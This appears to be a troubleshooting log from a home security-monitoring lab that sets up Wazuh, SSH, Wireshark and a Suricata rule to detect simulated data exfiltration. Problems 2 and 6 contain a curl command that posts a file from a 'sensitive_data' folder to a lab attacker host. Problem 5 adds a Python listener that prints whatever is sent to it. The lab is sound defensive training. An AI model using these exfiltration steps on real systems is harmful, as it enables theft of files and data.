# 🔧 Troubleshooting Log — ShadowSOC Lab

Every real error encountered during this lab, documented exactly as it happened.

---

## Problem 1 — Wrong Package Format (RPM on Ubuntu)

**Symptom:**
```
sudo: rpm: command not found
Failed to enable unit: Unit file wazuh-agent.service does not exist.
```

**Root cause:**
Downloaded the RPM (Red Hat / Fedora) package and tried to install it on Ubuntu,
which uses the DEB/APT package format. These are incompatible.

**Fix:**
```bash
# Remove wrong file
rm wazuh-agent-4.7.5-1.x86_64.rpm

# Download correct Ubuntu DEB package
wget https://packages.wazuh.com/4.x/apt/pool/main/w/wazuh-agent/wazuh-agent_4.7.5-1_amd64.deb

# Install correctly
sudo WAZUH_MANAGER='<IP>' WAZUH_AGENT_NAME='Ubuntu-Agent' dpkg -i ./wazuh-agent_4.7.5-1_amd64.deb
```

**Rule:** Ubuntu/Debian = `.deb`. Fedora/CentOS/RHEL = `.rpm`. Never mix them.

---

## Problem 2 — curl: (26) Failed to open/read local data

**Symptom:**
```
curl: (26) Failed to open/read local data from file/application
```

**Root cause:**
Running `curl -F "file=@company.txt"` from the home directory (`~`),
but `company.txt` is inside `~/sensitive_data/`. The `@filename` syntax
requires the file to exist in the current working directory.

**Fix:**
```bash
cd ~/sensitive_data
curl -X POST -F "file=@company.txt" http://192.168.122.67:8080
```

**Verify file exists:**
```bash
ls ~/sensitive_data/
# Should show: company.txt  customers.txt  salaries.txt
```

---

## Problem 3 — SSH Connection Refused to Kali

**Symptom:**
```
ssh: connect to host 192.168.122.67 port 22: Connection refused
lost connection
```

**Root cause:**
OpenSSH server was not installed on Kali Linux.
`Connection refused` specifically means port 22 is closed (not firewalled — that would be `timeout`).

**Fix:**
```bash
# On Kali:
sudo apt update
sudo apt install openssh-server -y
sudo systemctl enable ssh
sudo systemctl start ssh
sudo systemctl status ssh
# Should show: active (running)
```

**Verify:**
```bash
# From Ubuntu:
ssh kali@192.168.122.67
# Should prompt for password, not refuse
```

---

## Problem 4 — Wireshark Shows No Network Interfaces

**Symptom:**
Wireshark opens but the interface list is empty. No traffic graphs visible.

**Root cause:**
The user was added to the `wireshark` group but the session was not refreshed.
Linux group membership changes only take effect after a new login session or reboot.

**Fix:**
```bash
# Verify you're in the wireshark group
groups
# If "wireshark" not listed:
sudo usermod -aG wireshark $USER

# Reboot (logout/login is NOT sufficient for KVM sessions)
sudo reboot

# After reboot, verify
groups
# Should include "wireshark"

# Then open wireshark — interfaces should appear
wireshark
```

**Additional fix if still no interfaces:**
```bash
sudo dpkg-reconfigure wireshark-common
# Select: YES

sudo chmod +x /usr/bin/dumpcap
sudo setcap cap_net_raw,cap_net_admin=eip /usr/bin/dumpcap
```

---

## Problem 5 — HTTP POST Returns 501 Error

**Symptom:**
```
curl: HTTP 501 Unsupported method ('POST')
```

**Root cause:**
Python's built-in `http.server` module (`python3 -m http.server`) only implements
GET and HEAD HTTP methods. It returns 501 for any POST request.

**This is expected behavior — not an error.**

**Why it still works for the lab:**
- The POST request still reaches the Kali server ✅
- The HTTP traffic is still captured in the PCAP ✅
- Suricata's HTTP POST rule still fires ✅
- Kali's server logs show the request with timestamp ✅

**If you need a real POST handler (for advanced labs):**
```python
# Save as receiver.py on Kali
from http.server import HTTPServer, BaseHTTPRequestHandler

class Handler(BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers['Content-Length'])
        data = self.rfile.read(length)
        print(f"Received: {data}")
        self.send_response(200)
        self.end_headers()

HTTPServer(('0.0.0.0', 8080), Handler).serve_forever()
```

```bash
python3 receiver.py
```

---

## Problem 6 — Suricata Not Detecting HTTP POST

**Symptom:**
HTTP POST exfiltration runs but no alert appears in `fast.log`.

**Root cause:**
Either (a) Suricata was not restarted after adding the rule, or (b) `curl` was run
from the wrong directory and the POST never actually sent.

**Fix:**
```bash
# Step 1: Verify rule exists
sudo cat /etc/suricata/rules/local.rules

# Step 2: Restart Suricata
sudo systemctl restart suricata

# Step 3: Navigate to correct directory
cd ~/sensitive_data

# Step 4: Run attack
curl -X POST -F "file=@company.txt" http://192.168.122.67:8080

# Step 5: Check log
sudo tail -f /var/log/suricata/fast.log
```

---

## Summary Table

| # | Problem | Root Cause | Fix |
|---|---|---|---|
| 1 | `rpm: command not found` | RPM package on Ubuntu | Download `.deb` version |
| 2 | `curl: (26) error` | Wrong working directory | `cd ~/sensitive_data` first |
| 3 | `Connection refused` to Kali | SSH server not installed | `apt install openssh-server` on Kali |
| 4 | Wireshark no interfaces | Group change needs reboot | Reboot after `usermod -aG wireshark` |
| 5 | HTTP POST returns 501 | Python server doesn't handle POST | Expected — detection still works |
| 6 | Suricata not detecting | Rule not reloaded | `sudo systemctl restart suricata` |
